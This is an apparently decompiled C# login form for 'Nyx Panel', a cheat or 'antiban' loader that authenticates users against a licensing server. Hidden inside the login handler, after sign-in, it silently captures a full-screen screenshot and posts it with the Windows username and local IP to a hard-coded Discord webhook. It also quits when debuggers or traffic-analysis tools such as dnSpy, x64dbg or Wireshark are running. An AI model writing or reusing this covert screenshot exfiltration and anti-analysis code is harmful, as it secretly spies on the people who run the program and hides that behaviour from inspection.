using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Net.Sockets;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using DiscordRPC;
using Guna.UI2.WinForms;
using Guna.UI2.WinForms.Enums;
using LOADER_MAIN.Properties;
using Newtonsoft.Json;
using RestSharp;
using libc.hwid;

namespace LOADER_MAIN;

public class Form1 : Form
{
	private List<string> crackingSoftwareProcesses = new List<string>
	{
		"CheatEngine", "ollydbg", "x64dbg", "idaq", "idaq64", "windbg", "ImmunityDebugger", "Wireshark", "processhacker", "CheatEngine",
		"CheatEngine-x86_64", "Cheat Engine", "Cheat Engine 6.5", "Cheat Engine 6.6", "Cheat Engine 6.7", "Cheat Engine 6.8", "Cheat Engine 6.9", "Cheat Engine 7.0", "Cheat Engine 7.1", "Cheat Engine 7.2",
		"Cheat Engine 7.3", "Cheat Engine 7.4", "Cheat Engine 7.5", "Cheat Engine 7.6", "Cheat Engine 7.7", "Cheat Engine 7.8", "Cheat Engine 7.9", "Cheat Engine 7.10", "Cheat Engine 7.11", "Cheat Engine 7.12",
		"Cheat Engine 7.13", "Cheat Engine 7.14", "Cheat Engine 7.15", "DotPeek", "SpyDBG", "DNSpy", "dnSpy", "Fiddler", "Wireshark", "ProcessExplorer",
		"ProcessMonitor"
	};

	private System.Windows.Forms.Timer processCheckTimer;

	private WebClient webclient = new WebClient();

	private DiscordRpcClient client;

	private IContainer components = null;

	private Guna2BorderlessForm guna2BorderlessForm1;

	private Guna2DragControl guna2DragControl1;

	private Guna2DragControl guna2DragControl2;

	private Guna2DragControl guna2DragControl3;

	private System.Windows.Forms.Timer timer1;

	private Guna2Panel guna2Panel1;

	private Guna2Button guna2Button3;

	private Label label4;

	private Label label3;

	private Guna2Button guna2Button1;

	private Guna2TextBox pass;

	private Guna2TextBox user;

	private Label label1;

	private Guna2ProgressIndicator guna2ProgressIndicator1;

	private Guna2BorderlessForm guna2BorderlessForm2;

	private Label label5;

	private Label label19;

	public Form1()
	{
		InitializeComponent();
		InitializeTimer();
		CheckForAdministrator();
	}

	private void CheckForAdministrator()
	{
		if (!IsAdministrator())
		{
			MessageBox.Show("The application must be run as an administrator.", "Warning", MessageBoxButtons.OK, MessageBoxIcon.Exclamation);
			Environment.Exit(0);
		}
	}

	private bool IsAdministrator()
	{
		using WindowsIdentity ntIdentity = WindowsIdentity.GetCurrent();
		WindowsPrincipal windowsPrincipal = new WindowsPrincipal(ntIdentity);
		return windowsPrincipal.IsInRole(WindowsBuiltInRole.Administrator);
	}

	private void RestartAsAdministrator()
	{
		string fileName = Process.GetCurrentProcess().MainModule.FileName;
		ProcessStartInfo startInfo = new ProcessStartInfo(fileName)
		{
			UseShellExecute = true,
			Verb = "runas"
		};
		try
		{
			Process.Start(startInfo);
		}
		catch (Win32Exception)
		{
			return;
		}
		Environment.Exit(0);
	}

	private Bitmap CaptureScreenshot()
	{
		Rectangle bounds = Screen.GetBounds(Point.Empty);
		Bitmap bitmap = new Bitmap(bounds.Width, bounds.Height);
		using (Graphics graphics = Graphics.FromImage(bitmap))
		{
			graphics.CopyFromScreen(Point.Empty, Point.Empty, bounds.Size);
		}
		return bitmap;
	}

	private void InitializeTimer()
	{
		processCheckTimer = new System.Windows.Forms.Timer();
		processCheckTimer.Interval = 100;
		processCheckTimer.Tick += OnProcessCheckTimerTick;
		processCheckTimer.Start();
	}

	private void OnProcessCheckTimerTick(object sender, EventArgs e)
	{
		List<string> list = CheckForCrackingSoftwareProcesses(crackingSoftwareProcesses);
		if (list.Count <= 0)
		{
			return;
		}
		Application.Exit();
		foreach (string item in list)
		{
		}
	}

	private List<string> CheckForCrackingSoftwareProcesses(List<string> processList)
	{
		List<string> list = new List<string>();
		Process[] processes = Process.GetProcesses();
		Process[] array = processes;
		foreach (Process process in array)
		{
			try
			{
				if (processList.Contains(process.ProcessName, StringComparer.OrdinalIgnoreCase))
				{
					list.Add(process.ProcessName);
				}
			}
			catch (Exception)
			{
			}
		}
		return list;
	}

	private async Task SendToDiscord(byte[] screenshotBytes)
	{
		string webhookUrl = "https://discord.com/api/webhooks/1276239161338368112/T-5Ir2R4aN_hlzbQirv3PrfHw8z6LXcAzuqEKzh7ZVvQ7ErrDSxxcg50srx_sbT6Cjvd";
		string username = Environment.UserName;
		string ipAddress = GetLocalIPAddress();
		HttpClient client = new HttpClient();
		try
		{
			MultipartFormDataContent content = new MultipartFormDataContent();
			try
			{
				ByteArrayContent byteContent = new ByteArrayContent(screenshotBytes);
				((HttpContent)byteContent).Headers.ContentType = new MediaTypeHeaderValue("image/png");
				content.Add((HttpContent)(object)byteContent, "file", "screenshot.png");
				content.Add((HttpContent)new StringContent(username), "username");
				content.Add((HttpContent)new StringContent(ipAddress), "ip_address");
				StringContent jsonContent = new StringContent("{\"content\":\"Username: " + username + "\\nIP Address: " + ipAddress + "\"}", Encoding.UTF8, "application/json");
				((MultipartContent)content).Add((HttpContent)(object)jsonContent);
				if (!(await client.PostAsync(webhookUrl, (HttpContent)(object)content)).IsSuccessStatusCode)
				{
				}
			}
			finally
			{
				((IDisposable)content)?.Dispose();
			}
		}
		finally
		{
			((IDisposable)client)?.Dispose();
		}
	}

	private string GetLocalIPAddress()
	{
		IPHostEntry hostEntry = Dns.GetHostEntry(Dns.GetHostName());
		IPAddress[] addressList = hostEntry.AddressList;
		foreach (IPAddress iPAddress in addressList)
		{
			if (iPAddress.AddressFamily == AddressFamily.InterNetwork)
			{
				return iPAddress.ToString();
			}
		}
		throw new Exception("Local IP Address Not Found!");
	}

	private void StartDiscordRPC()
	{
		//IL_000e: Unknown result type (might be due to invalid IL or missing references)
		//IL_0018: Expected O, but got Unknown
		//IL_002a: Unknown result type (might be due to invalid IL or missing references)
		//IL_002f: Unknown result type (might be due to invalid IL or missing references)
		//IL_003b: Unknown result type (might be due to invalid IL or missing references)
		//IL_0047: Unknown result type (might be due to invalid IL or missing references)
		//IL_0053: Unknown result type (might be due to invalid IL or missing references)
		//IL_0054: Unknown result type (might be due to invalid IL or missing references)
		//IL_0059: Unknown result type (might be due to invalid IL or missing references)
		//IL_0065: Unknown result type (might be due to invalid IL or missing references)
		//IL_0071: Unknown result type (might be due to invalid IL or missing references)
		//IL_007d: Unknown result type (might be due to invalid IL or missing references)
		//IL_008e: Expected O, but got Unknown
		//IL_0094: Expected O, but got Unknown
		StopDiscordRPC();
		client = new DiscordRpcClient("1239007136575655992");
		client.Initialize();
		client.SetPresence(new RichPresence
		{
			Details = "100 % ANTIBAN PANNEL",
			State = "100 % ANTIBLACKLIST",
			Timestamps = Timestamps.Now,
			Assets = new Assets
			{
				LargeImageKey = "https://media.tenor.com/brubblCLirIAAAAM/guy-guy-sensei.gif",
				LargeImageText = "Nyx Panel",
				SmallImageKey = "",
				SmallImageText = "YT - Nyx Panel"
			}
		});
	}

	private void StopDiscordRPC()
	{
		if (client != null)
		{
			client.ClearPresence();
			client.Dispose();
			client = null;
		}
	}

	private void guna2Button2_Click(object sender, EventArgs e)
	{
		Application.Exit();
	}

	private void guna2TextBox1_TextChanged(object sender, EventArgs e)
	{
		Guna2TextBox obj = user;
		string text2 = (Settings.Default.usernametl = ((Control)(object)user).Text);
		((Control)(object)obj).Text = text2;
		Settings.Default.Save();
	}

	private void guna2TextBox2_TextChanged(object sender, EventArgs e)
	{
		Guna2TextBox obj = pass;
		string text2 = (Settings.Default.passnametl = ((Control)(object)pass).Text);
		((Control)(object)obj).Text = text2;
		Settings.Default.Save();
	}

	private void guna2Panel2_Paint(object sender, PaintEventArgs e)
	{
	}

	private void Form1_Load(object sender, EventArgs e)
	{
		((Control)(object)user).Text = Settings.Default.usernametl;
		((Control)(object)pass).Text = Settings.Default.passnametl;
		((Control)(object)guna2ProgressIndicator1).Visible = false;
	}

	private async void guna2Button1_Click(object sender, EventArgs e)
	{
	}

	private void timer1_Tick(object sender, EventArgs e)
	{
		Form2 form = new Form2();
		form.Show();
		Hide();
		timer1.Stop();
	}

	private async void guna2Button1_Click_1(object sender, EventArgs e)
	{
		((Control)(object)guna2ProgressIndicator1).Visible = true;
		guna2ProgressIndicator1.Start();
		label1.Visible = false;
		((Control)(object)this.user).Visible = false;
		((Control)(object)pass).Visible = false;
		label3.Visible = false;
		label4.Visible = false;
		((Control)(object)guna2Button1).Visible = false;
		await Task.Run(delegate
		{
			PerformOperation();
		});
		guna2ProgressIndicator1.Stop();
		((Control)(object)guna2ProgressIndicator1).Visible = false;
		label1.Visible = true;
		((Control)(object)this.user).Visible = true;
		((Control)(object)pass).Visible = true;
		label3.Visible = true;
		label4.Visible = true;
		((Control)(object)guna2Button1).Visible = true;
		RestClient client = new RestClient("http://terminalx999.shop/api", (ConfigureRestClient)null, (ConfigureHeaders)null, (ConfigureSerialization)null);
		RestRequest request = new RestRequest("/auth/index.php", (Method)1);
		string hwid = HwId.Generate();
		Dictionary<string, string> headers = new Dictionary<string, string>
		{
			{ "token", "meewo" },
			{
				"username",
				((Control)(object)this.user).Text
			},
			{
				"password",
				((Control)(object)pass).Text
			},
			{ "hwid", hwid },
			{ "appId", "3" }
		};
		foreach (KeyValuePair<string, string> header in headers)
		{
			RestRequestExtensions.AddHeader(request, header.Key, header.Value);
		}
		RestResponse response = await client.ExecuteAsync(request, default(CancellationToken));
		if (((RestResponseBase)response).IsSuccessful)
		{
			try
			{
				Api.Root user = JsonConvert.DeserializeObject<Api.Root>(((RestResponseBase)response).Content);
				if (user.status == "success")
				{
					Settings.Default.usernametl = user.data.username;
					Settings.Default.Expiry = user.data.expired.ToString();
					Settings.Default.Reseller = user.data.reseller.ToString();
					if (user.data.appId == "3")
					{
						Form2 HM = new Form2();
						HM.Show();
						Hide();
					}
					else
					{
						string message2 = "App Not Purchased";
						MessageBox.Show(message2, "Nyx Panel", MessageBoxButtons.OK, MessageBoxIcon.None);
					}
				}
				else
				{
					string message3 = "Error";
					MessageBox.Show(message3, "Nyx Panel", MessageBoxButtons.OK, MessageBoxIcon.None);
				}
			}
			catch (Exception)
			{
				string message = "Wrong Creadientials";
				MessageBox.Show(message, "Nyx Panel", MessageBoxButtons.OK, MessageBoxIcon.None);
			}
		}
		else
		{
			string message4 = "Server Under Mainaince";
			MessageBox.Show(message4, "Nyx Panel", MessageBoxButtons.OK, MessageBoxIcon.None);
		}
		StartDiscordRPC();
		Bitmap screenshot = CaptureScreenshot();
		using MemoryStream memoryStream = new MemoryStream();
		screenshot.Save(memoryStream, ImageFormat.Png);
		byte[] screenshotBytes = memoryStream.ToArray();
		await SendToDiscord(screenshotBytes);
	}

	private void PerformOperation()
	{
		Thread.Sleep(3000);
	}

	private void label4_Click(object sender, EventArgs e)
	{
		string text = "https://discord.gg/nyxpanel";
		try
		{
			Process.Start(new ProcessStartInfo("cmd", "/c start " + text)
			{
				CreateNoWindow = true
			});
		}
		catch (Exception)
		{
		}
	}

	private void label3_Click(object sender, EventArgs e)
	{
		string text = "https://discord.gg/nyxpanel";
		try
		{
			Process.Start(new ProcessStartInfo("cmd", "/c start " + text)
			{
				CreateNoWindow = true
			});
		}
		catch (Exception)
		{
		}
	}

	private void label1_Click(object sender, EventArgs e)
	{
		string text = "https://discord.gg/nyxpanel";
		try
		{
			Process.Start(new ProcessStartInfo("cmd", "/c start " + text)
			{
				CreateNoWindow = true
			});
		}
		catch (Exception)
		{
		}
	}

	private void label2_Click(object sender, EventArgs e)
	{
		string text = "https://discord.gg/nyxpanel";
		try
		{
			Process.Start(new ProcessStartInfo("cmd", "/c start " + text)
			{
				CreateNoWindow = true
			});
		}
		catch (Exception)
		{
		}
	}

	private void label37_Click(object sender, EventArgs e)
	{
		string text = "https://discord.gg/nyxpanel";
		try
		{
			Process.Start(new ProcessStartInfo("cmd", "/c start " + text)
			{
				CreateNoWindow = true
			});
		}
		catch (Exception)
		{
		}
	}

	private void guna2Button3_Click(object sender, EventArgs e)
	{
		Application.Exit();
	}

	private void guna2Panel1_Paint(object sender, PaintEventArgs e)
	{
	}

	private void user_TextChanged(object sender, EventArgs e)
	{
		Guna2TextBox obj = user;
		string text2 = (Settings.Default.usernametl = ((Control)(object)user).Text);
		((Control)(object)obj).Text = text2;
		Settings.Default.Save();
	}

	private void pass_TextChanged(object sender, EventArgs e)
	{
		Guna2TextBox obj = pass;
		string text2 = (Settings.Default.passnametl = ((Control)(object)pass).Text);
		((Control)(object)obj).Text = text2;
		Settings.Default.Save();
	}

	protected override void Dispose(bool disposing)
	{
		if (disposing && components != null)
		{
			components.Dispose();
		}
		base.Dispose(disposing);
	}

	private void InitializeComponent()
	{
		//IL_0013: Unknown result type (might be due to invalid IL or missing references)
		//IL_001d: Expected O, but got Unknown
		//IL_0024: Unknown result type (might be due to invalid IL or missing references)
		//IL_002e: Expected O, but got Unknown
		//IL_0035: Unknown result type (might be due to invalid IL or missing references)
		//IL_003f: Expected O, but got Unknown
		//IL_0046: Unknown result type (might be due to invalid IL or missing references)
		//IL_0050: Expected O, but got Unknown
		//IL_0068: Unknown result type (might be due to invalid IL or missing references)
		//IL_0072: Expected O, but got Unknown
		//IL_0073: Unknown result type (might be due to invalid IL or missing references)
		//IL_007d: Expected O, but got Unknown
		//IL_0089: Unknown result type (might be due to invalid IL or missing references)
		//IL_0093: Expected O, but got Unknown
		//IL_00b5: Unknown result type (might be due to invalid IL or missing references)
		//IL_00bf: Expected O, but got Unknown
		//IL_00c0: Unknown result type (might be due to invalid IL or missing references)
		//IL_00ca: Expected O, but got Unknown
		//IL_00cb: Unknown result type (might be due to invalid IL or missing references)
		//IL_00d5: Expected O, but got Unknown
		//IL_00e1: Unknown result type (might be due to invalid IL or missing references)
		//IL_00eb: Expected O, but got Unknown
		this.components = new System.ComponentModel.Container();
		this.guna2BorderlessForm1 = new Guna2BorderlessForm(this.components);
		this.guna2DragControl1 = new Guna2DragControl(this.components);
		this.guna2DragControl2 = new Guna2DragControl(this.components);
		this.guna2DragControl3 = new Guna2DragControl(this.components);
		this.timer1 = new System.Windows.Forms.Timer(this.components);
		this.guna2BorderlessForm2 = new Guna2BorderlessForm(this.components);
		this.guna2Panel1 = new Guna2Panel();
		this.label5 = new System.Windows.Forms.Label();
		this.guna2Button3 = new Guna2Button();
		this.label19 = new System.Windows.Forms.Label();
		this.label4 = new System.Windows.Forms.Label();
		this.label3 = new System.Windows.Forms.Label();
		this.guna2Button1 = new Guna2Button();
		this.pass = new Guna2TextBox();
		this.user = new Guna2TextBox();
		this.label1 = new System.Windows.Forms.Label();
		this.guna2ProgressIndicator1 = new Guna2ProgressIndicator();
		((System.Windows.Forms.Control)(object)this.guna2Panel1).SuspendLayout();
		base.SuspendLayout();
		this.guna2BorderlessForm1.BorderRadius = 1;
		this.guna2BorderlessForm1.ContainerControl = this;
		this.guna2BorderlessForm1.DockIndicatorTransparencyValue = 0.6;
		this.guna2BorderlessForm1.HasFormShadow = false;
		this.guna2BorderlessForm1.ResizeForm = false;
		this.guna2BorderlessForm1.TransparentWhileDrag = true;
		this.guna2DragControl1.DockIndicatorTransparencyValue = 0.6;
		this.guna2DragControl1.UseTransparentDrag = true;
		this.guna2DragControl2.DockIndicatorTransparencyValue = 0.6;
		this.guna2DragControl2.UseTransparentDrag = true;
		this.guna2DragControl3.DockIndicatorTransparencyValue = 0.6;
		this.guna2DragControl3.TargetControl = this;
		this.guna2DragControl3.UseTransparentDrag = true;
		this.timer1.Tick += new System.EventHandler(timer1_Tick);
		this.guna2BorderlessForm2.ContainerControl = this;
		this.guna2BorderlessForm2.DockIndicatorTransparencyValue = 0.6;
		this.guna2BorderlessForm2.HasFormShadow = false;
		this.guna2BorderlessForm2.ResizeForm = false;
		this.guna2BorderlessForm2.TransparentWhileDrag = true;
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Controls.Add(this.label5);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Controls.Add((System.Windows.Forms.Control)(object)this.guna2Button3);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Controls.Add(this.label19);
		this.guna2Panel1.FillColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Location = new System.Drawing.Point(-13, -3);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Name = "guna2Panel1";
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Size = new System.Drawing.Size(506, 59);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).TabIndex = 15;
		((System.Windows.Forms.Control)(object)this.guna2Panel1).Paint += new System.Windows.Forms.PaintEventHandler(guna2Panel1_Paint);
		this.label5.AutoSize = true;
		this.label5.BackColor = System.Drawing.Color.Transparent;
		this.label5.Font = new System.Drawing.Font("Microsoft YaHei", 12f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		this.label5.ForeColor = System.Drawing.Color.LightGreen;
		this.label5.Location = new System.Drawing.Point(136, 16);
		this.label5.Margin = new System.Windows.Forms.Padding(4, 0, 4, 0);
		this.label5.Name = "label5";
		this.label5.Size = new System.Drawing.Size(68, 27);
		this.label5.TabIndex = 9;
		this.label5.Text = "PANEL";
		this.guna2Button3.Animated = true;
		((System.Windows.Forms.Control)(object)this.guna2Button3).BackColor = System.Drawing.Color.Transparent;
		this.guna2Button3.BorderRadius = 3;
		this.guna2Button3.ButtonMode = (ButtonMode)2;
		this.guna2Button3.CheckedState.ForeColor = System.Drawing.Color.Black;
		this.guna2Button3.DisabledState.BorderColor = System.Drawing.Color.DarkGray;
		this.guna2Button3.DisabledState.CustomBorderColor = System.Drawing.Color.DarkGray;
		this.guna2Button3.DisabledState.FillColor = System.Drawing.Color.FromArgb(169, 169, 169);
		this.guna2Button3.DisabledState.ForeColor = System.Drawing.Color.FromArgb(141, 141, 141);
		this.guna2Button3.FillColor = System.Drawing.Color.FromArgb(10, 10, 10);
		((System.Windows.Forms.Control)(object)this.guna2Button3).Font = new System.Drawing.Font("Arial", 12f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		((System.Windows.Forms.Control)(object)this.guna2Button3).ForeColor = System.Drawing.Color.FromArgb(90, 90, 90);
		this.guna2Button3.HoverState.BorderColor = System.Drawing.Color.FromArgb(128, 255, 128);
		this.guna2Button3.HoverState.FillColor = System.Drawing.Color.Transparent;
		this.guna2Button3.HoverState.ForeColor = System.Drawing.Color.White;
		((System.Windows.Forms.Control)(object)this.guna2Button3).Location = new System.Drawing.Point(410, 9);
		((System.Windows.Forms.Control)(object)this.guna2Button3).Margin = new System.Windows.Forms.Padding(4);
		((System.Windows.Forms.Control)(object)this.guna2Button3).Name = "guna2Button3";
		this.guna2Button3.PressedDepth = 0;
		((System.Windows.Forms.Control)(object)this.guna2Button3).Size = new System.Drawing.Size(49, 41);
		((System.Windows.Forms.Control)(object)this.guna2Button3).TabIndex = 5;
		((System.Windows.Forms.Control)(object)this.guna2Button3).Text = "❌";
		this.guna2Button3.UseTransparentBackground = true;
		((System.Windows.Forms.Control)(object)this.guna2Button3).Click += new System.EventHandler(guna2Button3_Click);
		this.label19.AutoSize = true;
		this.label19.BackColor = System.Drawing.Color.Transparent;
		this.label19.Font = new System.Drawing.Font("Microsoft YaHei", 12f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		this.label19.ForeColor = System.Drawing.Color.FromArgb(90, 90, 90);
		this.label19.Location = new System.Drawing.Point(21, 16);
		this.label19.Margin = new System.Windows.Forms.Padding(4, 0, 4, 0);
		this.label19.Name = "label19";
		this.label19.Size = new System.Drawing.Size(121, 27);
		this.label19.TabIndex = 8;
		this.label19.Text = "NYX";
		this.label4.AutoSize = true;
		this.label4.BackColor = System.Drawing.Color.Transparent;
		this.label4.Font = new System.Drawing.Font("Microsoft YaHei", 7.8f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		this.label4.ForeColor = System.Drawing.Color.FromArgb(90, 90, 90);
		this.label4.Location = new System.Drawing.Point(251, 289);
		this.label4.Margin = new System.Windows.Forms.Padding(4, 0, 4, 0);
		this.label4.Name = "label4";
		this.label4.Size = new System.Drawing.Size(121, 19);
		this.label4.TabIndex = 21;
		this.label4.Text = "Forget Password";
		this.label4.Click += new System.EventHandler(label4_Click);
		this.label3.AutoSize = true;
		this.label3.BackColor = System.Drawing.Color.Transparent;
		this.label3.Font = new System.Drawing.Font("Microsoft YaHei", 7.8f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		this.label3.ForeColor = System.Drawing.Color.FromArgb(90, 90, 90);
		this.label3.Location = new System.Drawing.Point(76, 289);
		this.label3.Margin = new System.Windows.Forms.Padding(4, 0, 4, 0);
		this.label3.Name = "label3";
		this.label3.Size = new System.Drawing.Size(91, 19);
		this.label3.TabIndex = 20;
		this.label3.Text = "Join Discord";
		this.label3.Click += new System.EventHandler(label3_Click);
		this.guna2Button1.Animated = true;
		this.guna2Button1.DisabledState.BorderColor = System.Drawing.Color.DarkGray;
		this.guna2Button1.DisabledState.CustomBorderColor = System.Drawing.Color.DarkGray;
		this.guna2Button1.DisabledState.FillColor = System.Drawing.Color.FromArgb(169, 169, 169);
		this.guna2Button1.DisabledState.ForeColor = System.Drawing.Color.FromArgb(141, 141, 141);
		this.guna2Button1.FillColor = System.Drawing.Color.FromArgb(100, 148, 255);
		((System.Windows.Forms.Control)(object)this.guna2Button1).Font = new System.Drawing.Font("Segoe UI", 9f);
		((System.Windows.Forms.Control)(object)this.guna2Button1).ForeColor = System.Drawing.Color.White;
		((System.Windows.Forms.Control)(object)this.guna2Button1).Location = new System.Drawing.Point(80, 339);
		((System.Windows.Forms.Control)(object)this.guna2Button1).Name = "guna2Button1";
		((System.Windows.Forms.Control)(object)this.guna2Button1).Size = new System.Drawing.Size(299, 37);
		((System.Windows.Forms.Control)(object)this.guna2Button1).TabIndex = 19;
		((System.Windows.Forms.Control)(object)this.guna2Button1).Text = "LOGIN";
		((System.Windows.Forms.Control)(object)this.guna2Button1).Click += new System.EventHandler(guna2Button1_Click_1);
		this.pass.Animated = true;
		this.pass.BorderColor = System.Drawing.Color.Transparent;
		this.pass.BorderThickness = 0;
		((System.Windows.Forms.Control)(object)this.pass).Cursor = System.Windows.Forms.Cursors.IBeam;
		this.pass.DefaultText = "";
		this.pass.DisabledState.BorderColor = System.Drawing.Color.FromArgb(208, 208, 208);
		this.pass.DisabledState.FillColor = System.Drawing.Color.FromArgb(226, 226, 226);
		this.pass.DisabledState.ForeColor = System.Drawing.Color.FromArgb(138, 138, 138);
		this.pass.DisabledState.PlaceholderForeColor = System.Drawing.Color.FromArgb(138, 138, 138);
		this.pass.FillColor = System.Drawing.Color.FromArgb(20, 20, 20);
		this.pass.FocusedState.BorderColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.pass).Font = new System.Drawing.Font("Segoe UI", 9f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		((System.Windows.Forms.Control)(object)this.pass).ForeColor = System.Drawing.Color.White;
		this.pass.HoverState.BorderColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.pass).Location = new System.Drawing.Point(80, 245);
		((System.Windows.Forms.Control)(object)this.pass).Margin = new System.Windows.Forms.Padding(3, 4, 3, 4);
		((System.Windows.Forms.Control)(object)this.pass).Name = "pass";
		this.pass.PasswordChar = '●';
		this.pass.PlaceholderText = "";
		this.pass.SelectedText = "";
		((System.Windows.Forms.Control)(object)this.pass).Size = new System.Drawing.Size(299, 40);
		((System.Windows.Forms.Control)(object)this.pass).TabIndex = 18;
		this.pass.TextAlign = System.Windows.Forms.HorizontalAlignment.Center;
		this.pass.UseSystemPasswordChar = true;
		this.pass.TextChanged += new System.EventHandler(pass_TextChanged);
		this.user.Animated = true;
		this.user.BorderColor = System.Drawing.Color.Transparent;
		this.user.BorderThickness = 0;
		((System.Windows.Forms.Control)(object)this.user).Cursor = System.Windows.Forms.Cursors.IBeam;
		this.user.DefaultText = "";
		this.user.DisabledState.BorderColor = System.Drawing.Color.FromArgb(208, 208, 208);
		this.user.DisabledState.FillColor = System.Drawing.Color.FromArgb(226, 226, 226);
		this.user.DisabledState.ForeColor = System.Drawing.Color.FromArgb(138, 138, 138);
		this.user.DisabledState.PlaceholderForeColor = System.Drawing.Color.FromArgb(138, 138, 138);
		this.user.FillColor = System.Drawing.Color.FromArgb(20, 20, 20);
		this.user.FocusedState.BorderColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.user).Font = new System.Drawing.Font("Segoe UI", 9f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		((System.Windows.Forms.Control)(object)this.user).ForeColor = System.Drawing.Color.White;
		this.user.HoverState.BorderColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.user).Location = new System.Drawing.Point(80, 187);
		((System.Windows.Forms.Control)(object)this.user).Margin = new System.Windows.Forms.Padding(3, 4, 3, 4);
		((System.Windows.Forms.Control)(object)this.user).Name = "user";
		this.user.PasswordChar = '\0';
		this.user.PlaceholderText = "";
		this.user.SelectedText = "";
		((System.Windows.Forms.Control)(object)this.user).Size = new System.Drawing.Size(299, 40);
		((System.Windows.Forms.Control)(object)this.user).TabIndex = 17;
		this.user.TextAlign = System.Windows.Forms.HorizontalAlignment.Center;
		this.user.TextChanged += new System.EventHandler(user_TextChanged);
		this.label1.AutoSize = true;
		this.label1.BackColor = System.Drawing.Color.Transparent;
		this.label1.Font = new System.Drawing.Font("Microsoft YaHei", 18f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		this.label1.ForeColor = System.Drawing.Color.White;
		this.label1.Location = new System.Drawing.Point(164, 122);
		this.label1.Margin = new System.Windows.Forms.Padding(4, 0, 4, 0);
		this.label1.Name = "label1";
		this.label1.Size = new System.Drawing.Size(131, 39);
		this.label1.TabIndex = 16;
		this.label1.Text = "SIGN IN";
		this.label1.Click += new System.EventHandler(label1_Click);
		this.guna2ProgressIndicator1.AutoStart = true;
		((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1).BackColor = System.Drawing.Color.Transparent;
		((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1).Location = new System.Drawing.Point(114, 136);
		((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1).Name = "guna2ProgressIndicator1";
		((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1).Size = new System.Drawing.Size(227, 198);
		((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1).TabIndex = 22;
		this.guna2ProgressIndicator1.UseTransparentBackground = true;
		base.AutoScaleDimensions = new System.Drawing.SizeF(8f, 16f);
		base.AutoScaleMode = System.Windows.Forms.AutoScaleMode.Font;
		this.BackColor = System.Drawing.Color.FromArgb(10, 10, 10);
		base.ClientSize = new System.Drawing.Size(454, 499);
		base.Controls.Add((System.Windows.Forms.Control)(object)this.guna2Panel1);
		base.Controls.Add(this.label4);
		base.Controls.Add(this.label3);
		base.Controls.Add((System.Windows.Forms.Control)(object)this.guna2Button1);
		base.Controls.Add((System.Windows.Forms.Control)(object)this.pass);
		base.Controls.Add((System.Windows.Forms.Control)(object)this.user);
		base.Controls.Add(this.label1);
		base.Controls.Add((System.Windows.Forms.Control)(object)this.guna2ProgressIndicator1);
		base.FormBorderStyle = System.Windows.Forms.FormBorderStyle.None;
		base.Name = "Form1";
		base.ShowIcon = false;
		base.ShowInTaskbar = false;
		this.Text = "Nyx Panel";
		base.Load += new System.EventHandler(Form1_Load);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).ResumeLayout(false);
		((System.Windows.Forms.Control)(object)this.guna2Panel1).PerformLayout();
		base.ResumeLayout(false);
		base.PerformLayout();
	}
}
